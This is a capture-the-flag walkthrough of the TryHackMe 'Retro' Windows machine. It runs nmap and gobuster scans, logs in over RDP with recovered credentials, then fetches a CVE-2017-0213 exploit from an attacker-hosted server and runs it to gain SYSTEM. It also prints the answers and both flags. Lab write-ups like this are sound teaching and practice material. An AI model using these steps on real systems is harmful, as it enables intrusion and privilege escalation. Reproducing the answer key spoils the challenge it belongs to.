# TryHackMe: Retro — Walkthrough

## Target
- Machine IP: `10.114.159.184`
- OS: Windows (`RetroWeb`)

## Answers at a glance
- Open ports: `80/tcp` (HTTP), `3389/tcp` (RDP)
- Web server: `Microsoft IIS httpd 10.0`
- Hidden directory: `/retro/` (WordPress)
- Username: `wade`
- Password: `parzival` (found in the website notes on the WordPress site)
- Privilege escalation: `CVE-2017-0213` Windows COM privilege escalation
- User flag: `3b99fbdc6d430bfb51c72c651a261927`
- Root flag: `7958b569565d7bd88d10c6f22d1c4063`

## 1. Port scan
Quick full TCP port sweep:

```bash
nmap -Pn -p- --min-rate 5000 -T4 10.114.159.184
```

Open ports:

```
80/tcp    open  http
3389/tcp  open  ms-wbt-server
```

Service/version detection on the open ports:

```bash
nmap -Pn -sC -sV -p 80,3389 10.114.159.184
```

Results:

```
80/tcp   open  http          Microsoft IIS httpd 10.0
| http-methods:
|_  Potentially risky methods: TRACE
|_http-title: IIS Windows Server

3389/tcp open  ms-wbt-server Microsoft Terminal Services
| ssl-cert: Subject: commonName=RetroWeb
| Not valid before: 2026-12-25T09:08:25
|_Not valid after:  2027-06-26T09:08:25
```

## 2. Web enumeration
Start with the common wordlist (found nothing at the web root):

```bash
gobuster dir -u http://10.114.159.184 -w /usr/share/seclists/Discovery/Web-Content/common.txt -t 50
```

Try with common extensions (still nothing at the web root):

```bash
gobuster dir -u http://10.114.159.184 -w /usr/share/seclists/Discovery/Web-Content/common.txt -x asp,aspx,txt,html,php,zip,bak,config,old -t 50
```

Use the DirBuster small wordlist — this finds the hidden directory:

```bash
gobuster dir -u http://10.114.159.184 -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-small.txt -t 50
```

Result:

```
retro   (Status: 301) [Size: 151] [--> http://10.114.159.184/retro/]
Retro   (Status: 301) [Size: 151] [--> http://10.114.159.184/Retro/]
```

On Kali the matching wordlist path is `/usr/share/dirbuster/wordlists/directory-list-2.3-small.txt`.

Enumerate inside `/retro/`:

```bash
gobuster dir -u http://10.114.159.184/retro/ -w /usr/share/seclists/Discovery/Web-Content/common.txt -x asp,aspx,txt,html,php,zip,bak,config,old -t 50
```

Discovered paths:

```
wp-admin/
wp-content/
wp-includes/
wp-login.php
xmlrpc.php
```

This confirms a **WordPress** site at:

```
http://10.114.159.184/retro/
http://10.114.159.184/retro/wp-login.php
```

## 3. Credentials
- Username found from the WordPress site: `wade`
- Password found in the website notes: `parzival`

## 4. RDP access
Connect to RDP as `wade` with the recovered password. Because the RDP certificate is self-signed (`CN=RetroWeb`), ignore the certificate warning:

```bash
xfreerdp /u:wade /p:parzival /cert:ignore /v:10.114.159.184
```

As soon as the Windows desktop opens, the user flag is on the desktop:

```
3b99fbdc6d430bfb51c72c651a261927
```

Notes:
- `xfreerdp3` on Arch only prompted for `Domain:` when no domain was supplied. FreeRDP v2 (`xfreerdp 2.11.7`) prompted for the password and connected with `/cert:ignore`.
- If using `xfreerdp3`, supplying a local domain works:

```bash
xfreerdp3 /u:wade /p:parzival /d:. /cert:ignore /v:10.114.159.184
```

## 5. Privilege escalation — CVE-2017-0213
CVE link:

```
https://github.com/SecWiki/windows-kernel-exploits/blob/master/CVE-2017-0213/CVE-2017-0213_x64.zip
```

Download and extract on the attack machine:

```bash
curl -fL -o CVE-2017-0213_x64.zip https://raw.githubusercontent.com/SecWiki/windows-kernel-exploits/master/CVE-2017-0213/CVE-2017-0213_x64.zip
unzip CVE-2017-0213_x64.zip -d CVE-2017-0213
```

Host the extracted exploit so the Windows target can download it via the RDP browser:

```bash
python3 -m http.server 8000 --bind 0.0.0.0 --directory /home/aliow/Downloads/CVE-2017-0213
```

Inside the Windows RDP session, open the browser and download:

```
http://192.168.192.9:8000/CVE-2017-0213_x64.exe
```

Run `CVE-2017-0213_x64.exe`. It opens a command prompt (seen at `C:\Windows\system32`). Check the privilege level:

```cmd
whoami
```

The shell runs as SYSTEM. Read the flag from the Administrator desktop:

```cmd
cd C:\Users\Administrator\Desktop
type root.txt
```

Output:

```
7958b569565d7bd88d10c6f22d1c4063
```

## Summary of flags
- User flag: `3b99fbdc6d430bfb51c72c651a261927`
- Root flag: `7958b569565d7bd88d10c6f22d1c4063`
